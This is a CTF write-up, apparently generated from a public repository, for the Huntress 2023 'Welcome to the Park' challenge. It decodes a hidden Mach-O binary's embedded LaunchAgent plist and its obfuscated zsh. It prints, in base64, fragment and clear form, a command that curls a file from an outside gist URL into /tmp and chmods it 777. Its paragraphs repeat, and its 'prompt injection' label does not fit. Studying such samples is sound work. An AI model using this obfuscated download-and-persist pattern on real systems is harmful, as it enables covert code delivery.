# Welcome to the Park (misc, 453 solves, 50 points)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9C6F79BD8340905D`
> Repository: JoanneBiltz/CTF-Writeups
> Original path: 2023_huntress_ct/misc_welcome_to_the_park/README.md
> Source: https://github.com/JoanneBiltz/CTF-Writeups/blob/e31e2bc42087a4887929291f1e6dbcc2c3ed5b4c/2023_huntress_ct/misc_welcome_to_the_park/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `ai_prompt_injection`
**Platform:** 2023 Huntress Ct
**Difficulty:** 

## Description

While looking through the files I found a bash doc that says # ls -a is your friend. There is a hidden folder .hidden. Inside is a file with no extension. Using file we get welcomeToThePark: Mach-O 64-bit arm64 executable, flags:. Using strings on the file I found a section that needed to be decoded and de-obfuscated. The de-obfuscated zhs code is:

## Concept

While looking through the files I found a bash doc that says # ls -a is your friend. There is a hidden folder .hidden. Inside is a file with no extension. Using file we get welcomeToThePark: Mach-O 64-bit arm64 executable, flags:. Using strings on the file I found a section that needed to be decoded and de-obfuscated. The de-obfuscated zhs code is:

## Objective

Reproduce the documented solution for Welcome to the Park (misc, 453 solves, 50 points) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

curl, strings, file, git

## Phases

### exploitation: Solution

While looking through the files I found a bash doc that says # ls -a is your friend. There is a hidden folder .hidden. Inside is a file with no extension. Using file we get welcomeToThePark: Mach-O 64-bit arm64 executable, flags:. Using strings on the file I found a section that needed to be decoded and de-obfuscated. The de-obfuscated zhs code is:

Documented artifact:
PD94bWwgdmVyc2lvbj0iMS4wIiBlbmNvZGluZz0iVVRGLTgiPz48IURPQ1RZUEUgcGxpc3QgUFVCTElDICItLy9BcHBsZS8vRFREIFBMSVNUIDEuMC8vRU4iICJodHRwOi8vd3d3LmFwcGxlLmNvbS9EVERzL1Byb3BlcnR5TGlzdC0xLjAuZHRkIj48cGxpc3QgdmVyc2lvbj0iMS4wIj48ZGljdD48a2V5PkxhYmVsPC9rZXk+PHN0cmluZz5jb20uaHVudHJlc3MuY3RmPC9zdHJpbmc+PGtleT5Qcm9ncmFtQXJndW1lbnRzPC9rZXk+PGFycmF5PjxzdHJpbmc+L2Jpbi96c2g8L3N0cmluZz48c3RyaW5nPi1jPC9zdHJpbmc+PHN0cmluZz5BMGI9J3RtcD0iJChtJztBMGJFUmhlWj0na3RlbXAgL3RtcC9YWCc7QTBiRVJoZVpYPSdYWFhYWFgpIic7QTBiRVI9JzsgY3VybCAtLSc7QTBiRT0ncmV0cnkgNSAtZiAnO0EwYkVSaD0nImh0dHBzOi8vJztBMGJFUmhlWlhEUmk9J2dpc3QuZ2l0aHUnO3hiRVI9J2IuY29tL3MnO2p1dVE9J3R1YXJ0amFzJztqdXVRUTdsN1g1PSdoL2E3ZDE4JztqdXVRUTdsN1g1eVg9JzdjNDRmNDMyNyc7anV1UVE3bDdYNXk9JzczOWI3NTJkMDM3YmU0NWYwMSc7anV1UVE3PSciIC1vICIke3RtcH0iOyBpJztqdXVRUTdsNz0nZiBbWyAtcyAiJHt0bXB9JztqdXVRUTdsN1g9JyIgXV07JztqdVFRN2w3WDV5PScgdGhlbiBjaG0nO2p1UVE3bD0nb2QgNzc3ICIke3RtcH0iOyAnO3pSTzNPVXRjWHQ9JyIke3RtcH0iJzt6Uk8zT1V0PSc7IGZpOyBybSc7elJPM09VdGNYdGVCPScgIiR7dG1wfSInO2VjaG8gLWUgJHtBMGJ9JHtBMGJFUmhlWn0ke0EwYkVSaGVaWH0ke0EwYkVSfSR7QTBiRX0ke0EwYkVSaH0ke0EwYkVSaGVaWERSaX0ke3hiRVJ9JHtqdXVRfSR7anV1UVE3bDdYNX0

### exploitation: Solution (command 2)

While looking through the files I found a bash doc that says # ls -a is your friend. There is a hidden folder .hidden. Inside is a file with no extension. Using file we get welcomeToThePark: Mach-O 64-bit arm64 executable, flags:. Using strings on the file I found a section that needed to be decoded and de-obfuscated. The de-obfuscated zhs code is:

Documented artifact:
A0b='tmp="$(m'
A0bERheZ='ktemp /tmp/XX'
A0bERheZX='XXXXXX)"'
A0bER='; curl --'
A0bE='retry 5 -f '
A0bERh='"https://'
A0bERheZXDRi='gist.githu'
xbER='b.com/s'
juuQ='tuartjas'
juuQQ7l7X5='h/a7d18'
juuQQ7l7X5yX='7c44f4327'
juuQQ7l7X5y='739b752d037be45f01'
juuQQ7='" -o "${tmp}"; i'
juuQQ7l7='f [[ -s "${tmp}'
juuQQ7l='" ]];'
juQQ7l7X5y=' then chm'
juQQ7l='od 777 "${tmp}"; '
zRO3OUtcXt='"${tmp}"'
zRO3OUt='; fi; rm'
zRO3OUtcXteB=' "${tmp}"'

### exploitation: Solution (command 3)

While looking through the files I found a bash doc that says # ls -a is your friend. There is a hidden folder .hidden. Inside is a file with no extension. Using file we get welcomeToThePark: Mach-O 64-bit arm64 executable, flags:. Using strings on the file I found a section that needed to be decoded and de-obfuscated. The de-obfuscated zhs code is:

Documented artifact:
tmp="$(mktemp /tmp/XXXXXX)"
curl --retry 5 -f "https://gist.github.com/stuartjash/a7d187c44f4327739b752d037be45f01" -o "${tmp}"; if [[ -s "${tmp}" ]]; then chmod 777 "${tmp}"; fi; rm "${tmp}"

## Source

- Repository: `JoanneBiltz/CTF-Writeups`
- Path: `2023_huntress_ct/misc_welcome_to_the_park/README.md`
- Commit: `e31e2bc42087a4887929291f1e6dbcc2c3ed5b4c`
- URL: https://github.com/JoanneBiltz/CTF-Writeups/blob/e31e2bc42087a4887929291f1e6dbcc2c3ed5b4c/2023_huntress_ct/misc_welcome_to_the_park/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
